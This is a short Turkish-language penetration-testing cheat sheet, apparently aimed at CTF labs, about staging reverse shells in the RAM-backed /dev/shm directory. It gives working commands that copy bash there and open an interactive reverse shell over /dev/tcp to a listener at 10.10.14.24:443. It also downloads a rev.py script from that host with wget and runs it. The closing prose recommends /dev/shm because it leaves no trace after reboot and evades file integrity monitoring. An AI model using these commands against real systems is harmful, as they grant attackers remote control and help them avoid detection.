## /dev/shm içine shell yazma sepebleri

+ **Eğer Shelimiz Hemen Ölüyorsa**
+ **Web Command Injection Sonrası Shell Anında Ölüyorsa**
+ **Kısıtlı Shell (rbash / Restricted Shell) Verildiğinde**
+ **Hedefte `nc`, `python`, `perl`, `curl`, `wget` Yoksa**
+ **HTTP İsteği Askıda Kalmasın / Timeout Olmasın İstiyorsan**
+. **WAF / Komut Uzunluğu / Tırnak Kaçışı Sorunu Olduğunda**

### kullanımı


```bash
cp /bin/bash /dev/shm/bash
chmod +x /dev/shm/bash
/dev/shm/bash -c '/dev/shm/bash -i >& /dev/tcp/10.10.14.24/443 0>&1'
```

### başka yöntem
+ sisteme kendi revshell.py dosyamızı indiriyoruz
+ sonra onu direkt `/dev/shm/r.py` içine atıyoruz
+ ve onu çalıştırıyoruz `python /dev/shm/r.py`

```bash
wget 10.10.14.24/rev.py -O /dev/shm/r.py;
python /dev/shm/r.py
```

###  `/dev/shm` Neden Tercih Edilir?

Sızma testlerinde ve CTF senaryolarında `/dev/shm` dizini, diğer geçici dizinlere göre önemli avantajlar sunar:
*   **Bellek Tabanlı ve Hızlıdır (tmpfs):** `/dev/shm` bir `tmpfs` dosya sistemidir, yani dosyalar diske değil doğrudan RAM'de (bellekte) tutulur. Bu, dosya okuma/yazma işlemlerini son derece hızlı hale getirir ve disk G/Ç darboğazlarını ortadan kaldırır.
*   **Genellikle Çalıştırma İzni Vardır (`noexec` Yok):** Birçok Linux dağıtımında `/dev/shm` varsayılan olarak `noexec` seçeneği olmadan bağlanır. Bu, indirilen bir script veya binary'nin doğrudan bu dizinden çalıştırılabilmesi anlamına gelir. Eğer yönetici `noexec` ayarını etkinleştirmişse, bu yöntem işe yaramaz ve `execve()` sistem çağrısı başarısız olur.
*   **İz Bırakmaz ve Temizlenir:** `tmpfs` olduğu için sistem yeniden başlatıldığında içeriği tamamen silinir. Bu, saldırganın sistemde kalıcı iz bırakma ihtiyacını ortadan kaldırır ve temizlik gerektirmez. Ayrıca, `/dev/shm` genellikle `1777` izinlerine sahiptir, yani herhangi bir kullanıcı buraya yazabilir.
*   **Tespit Edilmesi Daha Zordur:** Dosyalar diske yazılmadığı için geleneksel disk tabanlı dosya bütünlüğü izleme sistemleri (FIM) tarafından tespit edilmeleri daha zordur. Bu da onu "dosyasız" (fileless) saldırılar için cazip bir konum haline getirir.

